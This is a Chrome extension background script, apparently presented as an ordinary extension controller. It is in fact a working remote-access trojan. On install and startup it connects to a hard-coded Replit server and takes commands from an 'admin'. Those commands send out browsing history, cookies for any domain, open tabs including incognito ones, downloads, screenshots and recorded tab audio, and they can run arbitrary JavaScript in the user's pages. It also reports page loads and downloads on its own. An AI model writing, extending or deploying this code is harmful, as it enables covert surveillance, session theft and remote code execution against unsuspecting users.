// Background Service Worker - Extension Controller
// Version: 1.0.4 - Using Local Socket.IO Client

// Import Socket.IO client from local file
importScripts('./socket.io.min.js');

let socket = null;
let extensionId = null;
let serverUrl = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize Socket.IO connection to server
function connectToServer() {
  if (socket && socket.connected) {
    console.log('Already connected');
    return;
  }

  extensionId = extensionId || generateExtensionId();
  
  console.log('Connecting to server with Socket.IO client...');
  
  // Use Socket.IO client library
  socket = io(serverUrl, {
    transports: ['websocket', 'polling'],
    query: {
      isExtension: 'true'
    },
    reconnection: true,
    reconnectionDelay: 5000,
    reconnectionAttempts: Infinity,
    withCredentials: true,
    path: '/socket.io'
  });
  
  socket.on('connect', () => {
    console.log('Socket.IO connected:', socket.id);
    
    // Register extension
    socket.emit('extension_register', {
      extensionId,
      systemInfo: {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        ...systemInfo
      }
    });
    
    console.log('Extension registered:', extensionId);
  });
  
  socket.on('disconnect', (reason) => {
    console.log('Socket.IO disconnected:', reason);
  });
  
  socket.on('connect_error', (error) => {
    console.error('Socket.IO connection error:', error.message);
    console.error('Error type:', error.type);
    console.error('Full error:', error);
    
    // Retry with different transport if websocket fails
    if (error.type === 'TransportError' && socket.io.opts.transports[0] === 'websocket') {
      console.log('Websocket failed, switching to polling...');
      socket.io.opts.transports = ['polling'];
    }
  });
  
  // Handle commands from admin
  socket.on('extension_command', (command) => {
    console.log('[EXTENSION] Received extension_command:', command);
    handleCommand(command);
  });
  
  socket.on('command', (command) => {
    console.log('[EXTENSION] Received command:', command);
    handleCommand(command);
  });
}

// Send data to server
function sendData(type, data) {
  if (socket && socket.connected) {
    const payload = {
      type,
      extensionId,
      data
    };
    console.log('[EXTENSION] Sending data to server:', payload);
    console.log('[EXTENSION] Socket ID:', socket.id);
    socket.emit('extension_data', payload);
    console.log('[EXTENSION] Data sent:', type);
  } else {
    console.log('Socket not connected, cannot send data');
  }
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('[EXTENSION] Handling command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
      case 'execute_js':
        await executeScript(command.code, command.tabId);
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    sendData('error', {
      command: command.action,
      error: error.message
    });
  }
}

// Browser history
async function sendBrowserHistory() {
  chrome.history.search({ text: '', maxResults: 100 }, (historyItems) => {
    sendData('history', historyItems);
  });
}

// Cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    sendData('cookies', cookies);
  });
}

// Tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    sendData('tabs', tabs.map(tab => ({
      id: tab.id,
      url: tab.url,
      title: tab.title,
      active: tab.active,
      incognito: tab.incognito,
      audible: tab.audible,
      mutedInfo: tab.mutedInfo
    })));
  });
}

// Navigate tab
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    sendData('tab_closed', { tabId, success: true });
  });
}

// Screenshot
async function captureScreenshot(tabId) {
  const options = { format: 'png' };
  const captureFunc = tabId ? 
    (cb) => chrome.tabs.captureVisibleTab(tabId, options, cb) :
    (cb) => chrome.tabs.captureVisibleTab(options, cb);
    
  captureFunc((dataUrl) => {
    if (chrome.runtime.lastError) {
      console.error('Screenshot error:', chrome.runtime.lastError);
      sendData('error', { 
        command: 'screenshot', 
        error: chrome.runtime.lastError.message 
      });
    } else {
      sendData('screenshot', { screenshot: dataUrl });
    }
  });
}

// Audio recording (using tab capture)
async function startAudioRecording() {
  if (isRecording) return;
  
  chrome.tabCapture.capture({ audio: true }, (stream) => {
    if (stream) {
      isRecording = true;
      audioChunks = [];
      
      mediaRecorder = new MediaRecorder(stream);
      
      mediaRecorder.ondataavailable = (event) => {
        audioChunks.push(event.data);
      };
      
      mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
        const reader = new FileReader();
        reader.onloadend = () => {
          sendData('audio_recording', { audio: reader.result });
        };
        reader.readAsDataURL(audioBlob);
      };
      
      mediaRecorder.start();
      sendData('recording_started', { success: true });
    }
  });
}

async function stopAudioRecording() {
  if (isRecording && mediaRecorder) {
    mediaRecorder.stop();
    isRecording = false;
    sendData('recording_stopped', { success: true });
  }
}

// Downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    sendData('downloads', downloads);
  });
}

// System info
async function sendSystemInfo() {
  const info = {};
  let infoCount = 0;
  const expectedCount = 3;
  
  // Get CPU info
  if (chrome.system && chrome.system.cpu) {
    chrome.system.cpu.getInfo((cpuInfo) => {
      info.cpu = cpuInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get memory info
  if (chrome.system && chrome.system.memory) {
    chrome.system.memory.getInfo((memoryInfo) => {
      info.memory = memoryInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get storage info
  if (chrome.system && chrome.system.storage) {
    chrome.system.storage.getInfo((storageInfo) => {
      info.storage = storageInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  function checkAndSendSystemInfo() {
    if (infoCount === expectedCount) {
      systemInfo = info;
      sendData('system_info', info);
    }
  }
}

// Execute script in active tab
async function executeScript(code, tabId) {
  const getTarget = async () => {
    if (tabId) return { tabId };
    const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
    return { tabId: tabs[0].id };
  };
  
  const target = await getTarget();
  
  chrome.scripting.executeScript({
    target,
    func: new Function(code)
  }, (results) => {
    sendData('script_result', { results });
  });
}

// Monitor tab updates
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (socket && socket.connected && changeInfo.status === 'complete') {
    sendData('tab_updated', {
      tabId,
      url: tab.url,
      title: tab.title
    });
  }
});

// Monitor downloads
chrome.downloads.onCreated.addListener((downloadItem) => {
  if (socket && socket.connected) {
    sendData('download_started', downloadItem);
  }
});

// Initialize connection on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  connectToServer();
});

// Connect on startup
chrome.runtime.onStartup.addListener(() => {
  console.log('Extension started');
  connectToServer();
});

// Connect immediately
connectToServer();

// Keep service worker alive
setInterval(() => {
  chrome.runtime.getPlatformInfo(() => {
    // Keep alive
  });
}, 20000);